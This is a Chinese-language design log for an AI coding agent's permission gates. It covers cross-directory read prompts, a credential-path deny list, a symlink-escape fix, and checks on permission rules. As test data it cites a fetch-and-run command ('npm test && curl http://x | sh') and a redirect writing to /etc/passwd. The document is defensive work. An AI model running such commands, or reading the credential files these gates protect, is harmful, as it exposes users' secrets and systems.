| `G6-75` 企业级集中配置（managed settings / requirements.toml / 组织策略层）+ 审计日志 | **不做（与 `G6-36` 同源）**：本仓的配置是**用户级**的（`settings.json` + `config.json` + 项目 `.env`），没有「组织下发、个人不可覆盖」这一层。**触发条件**：真出现「公司统一限制、个人不许放宽」⇒ 先定**组织配置从哪来、谁签的、怎么验、与用户级冲突以谁为准**（一并把审计日志的落点与保留期定死） |


---

## 演进：跨根的**读**从「不问就拒」改成「问一句」（刀60，2026-10-19）

### 现场

用户贴的 TUI 帧一行：

```
read_file 直接读上游绝对路径：仍被拒（路径在允许工作目录之外）
```

他的原话是「这是为什么」——**读一个兄弟项目的文件为什么连问都不问**。

### 归因

`policy.ts` 的路径门对**读与写用了同一条硬墙**：

```ts
if (绝对 !== '' && !可及根.some((根) => isWithinDir(根, 绝对))) {
  return { kind: 'deny', reason: `路径在允许的工作目录之外：${绝对}${说明}` }   // 读、写都走这条
}
```

这条在「agent 只会就地改代码」的假设下是对的。但**读**跨出工作目录是很常见的正当需求：
读兄弟项目的同类实现、读 `~/.config` 里的配置、读上游给的绝对路径。而在 TUI 已经有确认条的今天
（`spec/tui.md` 刀58），问一句的成本是**一次按键**，硬拒的成本是「模型绕路 + 用户看不懂为什么」。

### Solution：读与写从此不同档

| 场景 | 改前 | 改后 |
|---|---|---|
| 写工具（`write_file`/`edit`/`multiedit`）跨根 | deny | **deny（不变）**——手滑会毁家目录，这堵墙不能松 |
| 只读工具（`read_file`/`lsp`/`grep`/`glob`）跨根，命中**凭据短名单** | deny | **deny**——读到了就等于泄露，而 agent 需要凭证应该走 env |
| 只读工具跨根，其余路径 | deny | **ask**（`可会话记忆`、风险档 `medium`） |

凭据短名单（`policy.ts` 的 `凭据类路径`，不复用 `git-commit.ts` 的 `SENSITIVE_RE`——那边管「别提交进
git」、放行 `*.example`/`fixtures/`，口径不同）：`.ssh` / `.aws` / `.gnupg` / `.docker` / `.kube` /
`.config/gcloud`、`.env*`、`.netrc` / `.npmrc` / `.pgpass`、`id_*`（含 `.pub`）、`credentials*` /
`secrets*`、`*.pem|key|p12|pfx|keystore`。

**没有确认通道的入口（headless / CI / `run`）不会因此变成放行**：ask 之后由 `resolvePermissionAsk`
fail-safe 拒（`spec/permission-response.md` 决策 1 那条「无通道 = 拒」）。

### 判据

`packages/core/test/agent/policy.test.ts`（新增一节 + 六条既有判据跟着决策改）：

- ★ 只读工具跨根 ⇒ `ask`，问句里**写明那个绝对路径**与工具名（用户手上只有这一句，认不出对象就等于闭眼批），
  且选项里带着 `allow-session`（产品侧才有「批一次、后面别再问」的余地）。
- ★ 写工具跨根 ⇒ 仍是 `deny`（`write_file`/`edit`/`multiedit` 逐个过）。
- ★ 凭据类六种路径 ⇒ `deny`，理由里含「凭据」。
- ★ 工作目录内一切照旧；`.env` 在**目录内**不被这条误伤（跨根才进短名单）。
- 既有判据从 `toBe('deny')` 改成 `toBe('ask')` 的五处，每处都补了「问句里有没有那个路径」——
  否则「改成 ask」会变成一条空转的断言（判据要跟着决策走，但不能因此变松）。

**变异验证 4/4**（实跑并已还原）：把跨根那一支改回无条件 `deny` ⇒ 上列 8 条判据全红。

### 边界（如实记）

- ~~**TUI 只给两档**（允许这一次 / 拒绝），所以 `可会话记忆: true` 目前**读不出效果**~~ ——
  **已补（刀67，`spec/permission-response.md` 演进节）**：TUI 的权限确认改走结构化选项表
  （`askPermission` 优先于 `askUser`），确认条上摆出「本会话总是允许」，选中即写会话账本
  （`SessionGrants`，纯内存），dispatch 的读门命中就不再问——判据是 `tui-interactive-e2e.test.ts`
  里那条真 pty（按 `2` 之后同一个工具的第二次调用不再弹条）。
  **持久那一档已补（刀67b，`spec/permission-response.md` 演进节，2026-10-20）**：`PolicyConfig.可持久化规则`
  为真时，能算清范围的 ask 多一个「总是允许（写进设置）」选项，规则**由 `问()` 预置在选项的 `effect` 里**——
  只有这一层知道这次的事实（bash 是**整条命令**的 token 前缀，不是首词；跨根读是**目录**前缀
  `dirname`）。`可持久化规则` 是**装配声明**：宿主得真能落盘才配拥有这个按钮，所以
  `daluo serve`（`/settings` 白名单不含 `permission.rules`）不声明 ⇒ 那条路上按钮不出现。
  **拿不到规则形状的 ask 一律不给这一档**：`ask.paths` / `ask.commands` 命中（那是用户自己在设置里写的
  匹配器，一次点击不该把它收窄成单条）、交互式终端（每次进去是不同的代码，没有可写的前缀）、
  无沙箱档的文件写（规则形状是目录级，一次点击等于放开整个目录树的**写**）。`modify`（改后批准）
  在 TUI 没有呈现面（确认条没有编辑输入的位置），请求方给了也被过滤掉。
- **`readOnlyRoots`（技能目录）不变**：那是一条**显式配置**的额外可及根，与「用户当场点头」是两回事；
  配了它就不问、没配就问。
- **`readOnlyRoots` 现在有第二个来源**（刀64，`spec/permission-response.md` 演进节）：用户级设置
  `permission.readRoots` + TUI 的 `/allow-dir`。三份来源（技能根 / 设置 / 本会话）合成**同一个数组**
  交给 policy——`createPolicy` 每次 dispatch 现读 `config.readOnlyRoots`，所以推进去下一次调用即生效。
  **写侧一个字没变**：写工具的可及根仍只有 `cwd`（那条 `!只读工具` 的分界就是「只加读」的落点）。
- **`rules`（刀66，`spec/permission-response.md` 演进节）**：用户手写的规则表也在这一层读，但**插在两处**，
  这个位置本身就是安全语义 —— `deny` 在 `createPolicy` 返回的函数**最前面**（比任何自动放行都严，
  含 plan 只读与 danger-full），`allow` **只在 `问()` 这个唯一收口上**（于是它撬不动任何
  `return { kind: 'deny' }`：禁命令 / 逃逸 / 跨根写 / 凭据短名单都在调 `问()` 之前就返回了）。
  第二个机械保证同源：`问()` 里只有 `可会话记忆: true` 的 ask 才查规则，所以声明「不可记忆」的
  plan 只读约束与交互式终端天然不受规则影响。

## 演进：只读安全程序的**可配面**（`P1-11`，2026-10-21）

**缺陷对象**：`SAFE_READONLY_PROGRAMS` 是源码里的一个 `Set`（九个：`cat ls pwd echo head tail wc grep rg`）。
想加 `jq` / `fd` / `tree` / `bat` 就得**改源码重编译** —— 而「装了哪些只读工具」是**用户环境**的事实，
与 `permission.readRoots`（我自己有哪些目录）同性质，产品枚举不完。

**修法**：`settings.json` 的 `permission.readOnlyPrograms`（`string[]`）→ 装配层读出来 →
`PolicyConfig.extraReadOnlyPrograms` → `只读白名单(config)` 合并。不设就是空数组，**与改动前逐字等价**。

**两条边界是刻意的，都不是顺手**：

- **只加不减**：`extra` 只**并入**内置九个，不覆盖。删一条内置会让 `danger-full` 之外的档位悄悄变严，
  而写配置的人以为自己只是在「加一条」—— 收紧必须是显式动作（那是 `permission.rules` 的 `deny`），
  不该是一次「追加」的副作用。
- **放宽的是名单，不是判定**：加进来的程序仍然只在「整条命令都干净」时才算只读安全
  （档位 gate 那段：无动态词、无提权包装、无内层命令）。所以 `jq . x.json > /etc/passwd` 照样 ask ——
  `jq` 在白名单里，但**那条命令在写**。

**判据**（`core/test/agent/policy.test.ts` 4 条 + `cli/test/session-setup.test.ts` 1 条）：
追加的真的自动放行（改动前 ask）/ 只配了一个不连带放开别的 / 内置删不掉 /
带重定向与接危险命令仍 ask / danger-full 不受影响；cli 那条走**真跑一轮 bash**，数「问了几次」。

**变异 4/4 真红**：① `extra` 被忽略（改回原行为）→ core 判据红；② `extra` 覆盖而非追加 → 内置那条红；
③ 只回滚档位 gate 那一处接线 → 追加那条红；④ 装配层不读设置（`extraReadOnlyPrograms: []`）→ cli 判据红。

### 一次假绿的自我更正（记下来）

cli 那条判据的**第一版**是这样写的：配了清单后**不传 `ask` 回调**，断言返回的 `问题` 数组为空。
它一开始是绿的，但变异 M4（把装配层改成 `extraReadOnlyPrograms: []`，等于接线断掉）**照样绿**。

原因：**没有 ask 通道时 policy 直接 deny**，所以 `问题` 数组本来就是空的 —— 那条判据量的不是
「问不问」，是「有没有通道」。这正是「假绿的兜住形态」：被测对象在缺条件下走了另一条分支，
断言看的那条分支根本没被走到。

改法：**给 ask 回调并数调用次数**（`问过 += 1`），断言 `问过 === 0`。重做 M4 立刻红。
教训写在这里：判「不问」必须**提供问的通道**，否则「不问」与「问不了」在数据上无法区分。

## 演进：路径判定**按真身**（`P1-43`，2026-10-21）

**缺陷对象（先取证再动手）**：`isWithinDir` 的顺序是「字符串判内 ⇒ 直接 `true`」，realpath 只在字符串判**外**时兜底。
于是**界内的一个软链指向界外**时（`root/link/secret.txt`，`link → 别处`），字符串判定说「在内」（它确实以
`root` 开头），而真身已经在外面 —— 那是真逃逸。实测（真 fs 探针：`mkdtemp` + `symlink`）：

| | `isWithinDir(root, join(root, 'link', 'secret.txt'))` |
|---|---|
| 修复前 | `true`（**放行**） |
| 修复后 | `false`（拒） |

这条洞其实**早就被发现过**，但每次都在消费方各打一道补丁：`server/src/events.ts` 的 `resolveSessionFile` 与
`server/src/files.ts` 的 `resolveWorkspacePath` 都自己又算了一次 realpath。而 core 的**路径门**（policy 的
read/write 判定）与 **bash 逃逸门**（`inspectBashEscape`）没有 —— `read_file` 读 `root/link/x`、bash `cat link`
在 workspace 档下不问。三处补丁正是「该下沉到本体」的信号，所以修在 `isWithinDir`：

```ts
const realBase = canonicalize(base)
const realAbs = canonicalize(abs)
if (realBase !== undefined && realAbs !== undefined) return withinByString(realBase, realAbs)
return withinByString(base, abs) // 真身取不到（不存在/权限）⇒ 退回字符串判定
```

`canonicalize` 是既有的「对已存在部分取 realpath、再把不存在的尾段接回去」⇒ `write_file` 的**新文件**目标
（还不存在）照样判。macOS 的 `/var` ↔ `/private/var` 那条历史事故仍判内（两侧真身一致）。

**行为变化（写清，因为它有代价）**：

1. server 的两处补丁现在由本体先拦 ⇒ 拒绝文案从「会话目录之外（符号链接？）」变成「越界」；`static.ts` 的
   HTTP 码要**显式分档**：`..` 已在 URL 门里拒，剩下判外的就是「界内软链」，那要当 **404「没有这个文件」**
   （不告诉探测者这里有个指向外面的软链），不是 400。改的是 `resolveStaticTarget` 里那一行。
2. **代价**：每个路径判定多两次 `realpathSync`（OS 缓存后微秒级）。静态资源每请求各一次，可接受；换来的是
   三个消费面（core 路径门 / bash 逃逸 / server 两处）**同源**。
3. **潜在摩擦**：工作区里若有用**指向界外**的软链（monorepo 跨仓链接、链到全局 store 的 `node_modules`），
   在 workspace / read-only 档下会变成 ask —— 这是安全的默认（danger-full 档不判路径，行为不变）。
   重估条件：真出现「合法跨链读取被反复问」的现场 ⇒ 把它登记进只读可及根（`allowedRoots`），而不是放宽判定。

**判据**（`core/test/agent/bash-escape.test.ts`，真 fs）：界内软链 → 界外 ⇒ 判外；同目录正常路径仍判内。
**变异 1/1 真红**：把 `isWithinDir` 改回「字符串判内直接 `true`」⇒ 新判据红。既有 43 条（含 `/var` 逻辑路径、
`/a/bc` 前缀坑、跨盘符）全绿。

**取证后不做**（条目里的另外两项）：

- **NFKC**：本仓**没有**对路径做 NFKC 归一的地方（NFKC 只用在**内容清洗** `net/sanitize.ts`，防 ASCII smuggling）。
  这是对的：文件系统按字节匹配，归一后再判会指向**不同文件**（macOS 的 NFD 更糟）。上游那条攻击的前提是
  「判之前先把路径 NFKC 了」，本仓没有这个前提 ⇒ 无此面。**重估**：有人新增「路径归一化」时。
- **前缀攻击**：`withinByString` 用 `path.relative`（`rel === '..'` 或 `..${sep}` 前缀才算出去），`/a/bc` 不在
  `/a/b` 里 —— 判据早在（`bash-escape.test.ts` 的「经典前缀坑」那条）。无需改。

## 演进：规则自带自证（`P1-04`，2026-10-21）

**条目要的三件**（`execpolicy` 的 README 那套）：① justification 随规则走；② 规则自带 `match/not_match`
单测；③ 预检命令。**取证结论：① 与 ③ 早已在，真缺口只有 ②**。

- ① **理由随规则走**：`规则描述(rule)`（`action tool ← prefix`）是拒绝理由 / 确认条 / `/permissions` /
  预检理由的**共用一处**，不在两处各拼一遍；`policy.ts` 的 deny 分支把命中的那条规则原文带进 `reason`。
- ③ **预检命令**：`daluo policy check '<命令>' [--profile …]`（`cli/src/policy-check.ts`，`G6-16` 那节），
  用**与真实会话同一份装配**跑判定并如实说「会不会挂沙箱」。
- ② **自证**：没有——规则写了 `prefix` 之后，它到底会不会顺带放行 `npm test && curl …`，
  此前只能靠读源码（`tokenizeCommand` 对控制符一律 `ok:false` ⇒ 不命中）。这正是 `P1-04` 的真缺口。

### 落法

`PermissionRule` 加 `examples?: { match?: string[]; notMatch?: string[] }`（设置里手写，与 `action`/`tool`/
`prefix` 同层），样例的字符串**按这条规则的匹配维度**解释（shell ⇒ 命令；路径类 ⇒ 路径），由
`校验规则自证(rules, metaOf, 基点)`（`core/src/agent/permission-rules.ts`）**真跑一遍匹配器**：

- 三条纪律：**复用 `单条命中`**（自证若另写一份「作者以为的匹配」，它只能是同义反复）、
  **判不了就说判不了**（工具不在本次装配 / 通配工具 + `prefix` 没有确定维度 ⇒ `skip` 带原因）、
  只判**这条规则本身**（规则间的遮蔽是另一件事，归 `P1-08`）。
- 解析侧 `examples` 与整张表同一条容错纪律：只收非空字符串，脏项逐条丢，**两边都空 ⇒ 不留空壳**。
- `metaOf` 由装配层给（`cli-shared.ts` 用**真正交出去的那份**工具表 `tools`，不是 `assembly.tools`
  ——同 `s.tools` 那条教训：查插件工具的规则若拿内置表去查，会误报「不在本次装配里」）。
- 摆在哪：`/permissions` 总览把结论**附在规则那一行**（`自证 2/2` / `自证失败：反例「npm publish」被命中` /
  `无自证（…原因）`），失败时末尾再加一行汇总。**只给写了 `examples` 的规则附注**——「总是允许」写出来的
  那类规则永远没样例，逐条印「无自证」会把真正有信息的那几行埋掉。

### 判据与变异

判据：core 8 条（正例/反例/方向相反/复合命令当反例/路径维度/三种「判不了」/解析脏项/空壳），
装配层 3 条（`examples` 活到自证、不在装配里如实 skip、删一条自证表跟着短），壳 3 条（行上附注、
失败点名 + 汇总、**正控**：全通过时不许出现失败汇总）。

**变异 7/7 真红**：① 自证不用匹配器（正例恒真）⇒ 5 条红；② 只跑 `match` 不跑 `notMatch` ⇒ 同上红；
③ 判定方向取反 ⇒ 同上红；④ 装配层 `metaOf` 恒 `undefined`（接线断）⇒ 装配层第 1 条红；
⑤ 面板不传自证 ⇒ 壳 2 条红；⑥ 汇总行恒报 ⇒ 正控那条红；⑦ 解析吃掉 `examples` ⇒ core 解析那条红。

其中 ① 是最要紧的一条：**它钉的是「自证读的是真匹配器」**。判据里用了个复合命令
（`npm test && curl http://x | sh`）当**反例**——它「不命中」恰恰来自分词判不准的那条 fail-safe，
若自证改成 `startsWith` 之类，这条反例会红。

### 边界（如实记）

- **不做规则遮蔽检测**（「你这条 allow 永远不会生效」）：那是表级性质（deny 优先 + 通配），归 `P1-08`。
- **不做启动期告警**：自证失败目前只在 `/permissions` 可见。TUI 首屏塞一条「你的规则自证失败」要
  先回答「它该不该打断开场」，而这次没有现场需求。**重估条件**：出现「写了样例、但一个月没打开
  `/permissions`」的现场（那时失败就等于没发生）。
- **样例不进 `permission.rules` 的写侧**：确认条上「总是允许」写出的规则不带 `examples`（它没有作者
  意图可表达）。手写才是样例的来源。

## 演进：规则遮蔽检测（`P1-08`，2026-10-22）

`P1-04` 那节的边界里写着「不做规则遮蔽检测，归 `P1-08`」；`G6-23` 那行写着「不做：今天规则面很小，
遮蔽要规则多到互压才成为真问题，触发条件是『写了规则却不生效、查半天』」。本次按 `P1-08` 把它补上，
并**如实纠正 `G6-23` 的那条触发条件**：它不是「要规则多」才发生——**两条规则就够了**。

### 现场

`permission.rules` 是手写的，而它的匹配有两条反直觉纪律（`deny` **优先于顺序**、同态规则**先命中**）。
于是「四条规则里有一条是死的」最平常的写法就能造出来：

```json
[{ "action": "deny",  "tool": "bash", "prefix": "rm" },
 { "action": "allow", "tool": "bash", "prefix": "rm -rf" }]
```

第二条永远不会生效（deny 优先），而**屏上任何地方都不会说**。用户看到的现象是「我明明写了 allow，
它还是问我」——`/permissions` 会把两条都列出来，看起来都好好的。

### 落法（`agent/permission-rules.ts` 的 `遮蔽检测`）

- **完全遮蔽**（域包含）：这条永远不会生效。两种成因分开说，因为用户要做的事不同——
  「被 #N（deny …）整个覆盖 —— deny 优先（与书写顺序无关）」/「同态先命中」。
- **部分遮蔽**：无前缀的 `allow` 被同工具的带前缀 `deny` 挖掉一块 ⇒「只在 #N 之外生效，
  这个工具并没有全免问」。用户以为整工具免问，实际还有一段永远拒绝。
- **域包含用 `单条命中` 判，不再写一份前缀比较**：若 `deny` 命中「`allow.prefix` 这个字符串」，
  那么任何以该前缀开头的调用也以 `deny.prefix` 开头 ⇒ 整个域落在里面。自己写 `startsWith`
  会与真匹配器分叉（分词歧义、多路径只覆盖一半这两条纪律都在匹配器里）。
- **判不了就说不出口**：通配工具 + prefix（没有确定的匹配维度）、工具不在本次装配里 ⇒ 那一对不参与判定，
  **不报**（与 `校验规则自证` 的 `skip` 同一条纪律）。
- **序号与 `/permissions rm <序号>` 同一套**（1 起）：面板里摆出来就能照着删。

### 三条「不放大」的纪律（都有判据钉着）

1. **`deny` 优先与书写顺序无关**：`allow` 被**任何**一条 `deny` 覆盖都算死，哪怕 deny 写在后面。
2. **同态先命中**：`allow` 只被**更早的** `allow` 覆盖才算死；窄的写在前面、宽的在后面 ⇒ 都不死。
3. **`deny` 不会被 `allow` 遮蔽**——deny 永远赢，所以这不是遮蔽。这条**反向报错会让人去删一条还在
   生效的规则**（真的把安全面放宽），所以它比前两条更该有判据。

### 呈现面（两处，同一份判定）

- `/permissions`：规则表下面一段 `⚠ N 条规则被别的规则覆盖（这不是报错，是「你写的那条没在起作用」）`，
  逐条 `#序号 规则描述：说明`。这两个纯文本函数（`权限总览` / `遮蔽提示`）落在
  `cli/src/tui/permission-panel.ts`——它们与「开面板/采纳/回执」的接线无关，摆什么能单独判不必起 pty；
  顺带把 `panels.ts` 从 816 行压回 742 行（治本，没有上调 ceiling）。
- **TUI 起手一句**（`bootNotices`，与项目级设置告警同一条通道）：`权限规则里有 N 条永远不会生效：… ——
  详情与删除：/permissions`。**只报完全遮蔽**：部分遮蔽属于「打开面板才关心的事」，每次启动都拦一句
  会让这句提醒本身变成噪音（噪音的代价是下一次真出问题时没人看）。多条时只说第一条 + 余量，
  起手是一句话不是清单。

### 判据与变异

判据 core 8 条（`permission-shadow.test.ts`，用**真实的工具声明**——`bashTool` / `writeFileTool` 经
`toolMetaOf`，不手造 `{shell:true}`：手造的假声明会让判据与产品那份声明脱钩）+ 壳 3 条
（面板逐条带序号 / 无遮蔽不多说一句 / 起手只报完全遮蔽）+ 装配层 2 条（设置 → 解析 → 工具声明 →
`遮蔽检测` 全链；删完立刻不报）。

**变异 5/5 真红**：① deny 优先退化成「只认顺序」⇒ 2 条红；② 域包含退化成「只看工具名」⇒ 4 条红；
③ 面板不印遮蔽块 ⇒ 1 条红；④ 起手把部分遮蔽也报 ⇒ 1 条红；⑤ 装配层不接线（恒空表）⇒ 1 条红。

---

## 演进：企业级两条的 2026-10-23 复核 —— **审计**半边今天到底缺什么

**起因**：`spec/agent-parity-roadmap.md` 的 `P1-71` 行还写着「部分实现 / 缺口 = 组织策略层、审计日志独立出口
（散在事件日志里）」，而上面 `G6-75`/`G6-36` 早就判过「不做（无组织层）」。本次不是重复那次裁定，
而是把**审计那半边**逐件取证：事实到底在不在、缺的到底是哪一层、有没有人在用。

### 一、审计面今天**已经有的**（逐件带落点）

| 事实 | 落点 |
|---|---|
| 谁被问了什么、风险档、发起来源、给了哪些选项 | `ask/requested` 事件（`session/event/schema.ts` 的 `permissionOptions` + 风险档 + 来源） |
| **谁批的**（选了哪个按钮、是否放行） | `ask/answered`（`optionId` + 放行位） |
| **被拒**的结构化标记（不靠文案前缀） | `POLICY_DENY_CODE` + `agent/denial.ts` 的 `isDeniedToolResult`（有结构以结构为准，老日志才回落前缀） |
| 授权变更（谁、什么时候、为什么） | `authorization/ledger.ts` 的条目 = `decision` + `scope` + `at` + `source` + `history[]`；`daluo auth ls` 渲染「时刻 + 来源」 |
| 逐条工具执行 | `tool/batch` + `tool/result` |
| **字节级导出**（可当篡改证据） | `daluo log --export`（含首行格式头与行级校验和；与 HTTP `/sessions/export` 同语义） |

### 二、真缺的只有「跨会话 + 按安全相关性**过滤**」这一层

`daluo log` 只看**单个**会话的**尾部** N 条（`--lines` 缺省 20），没有类型过滤；账本条目里的 `history`
（多次变更）只渲染最后一条。也就是说：**事实一条不缺，缺的是「一眼列出」**。

### 三、量了真实使用面 ⇒ 审计出口**不做**

- 本仓 `.daluo/sessions` **86 份**会话日志 / **4137** 条事件里，`ask/requested` 只有 **3** 条；
- `~/.config/daluo/settings.json` 里**一条授权账本条目都没有**（全文件只有 `workspace.activeRoot` 与 `ui.theme`）
  ⇒ 今天既没有人回看安全决定，也没有可回看的授权变更。

按本仓既有口径（`P0-21`：可观测性已在事件日志里，再加一路等于第二个真相源；以及「没有消费方不铺空壳」），
**审计出口不做**。重估条件（两条，任一即做）：**(a)** 真出现「要跨会话按安全面回看」的现场（出事故要复盘
哪次被批准 / 给客户出合规报告）；**(b)** 授权账本开始有真实条目。那时第一步是**给 `daluo log` 加过滤**
（读现有事件，拒绝判定用 `isDeniedToolResult`/`POLICY_DENY_CODE`，不新开一份审计存储），账本 `history`
的渲染同批做。

### 四、组织层那半边：维持不做，但把**成本**写实

上游的形态不是「多读一个设置文件」，而是一条**分发渠道**（`claudecode` 亲读）：macOS 认
`com.anthropic.claudecode` 的 managed preferences（**只** `/Library/Managed Preferences/`，用户可写的
`~/Library/Preferences/` 不算）、Windows 认 `HKLM\SOFTWARE\Policies\ClaudeCode`（`HKCU` 最低优先级）、
Linux 走 `/etc/.../managed-settings.json`，外加远端来源与 drop-in 目录，**first-source-wins** 优先级
（`src/utils/settings/mdm/settings.ts` 316 行 + `managedPath.ts` + 常量/解析，另有 `pluginOnlyPolicy.ts`
把四个可定制面锁成「只认插件源」）。真做的话**代码只是小头**，大头是产品决策：谁签、怎么验、与用户级冲突
以谁为准、怎么让用户看见「你的设置被压了」（本仓已有 `bootNotices` 这条通道可挂 —— 「你写的东西没生效」
正是它现役的两类之一）。

`G6-36`（组织级 deny 不可被用户 `Allow always` 覆盖）与 `G6-75` 同源，本次复核**不改变**它的裁定。
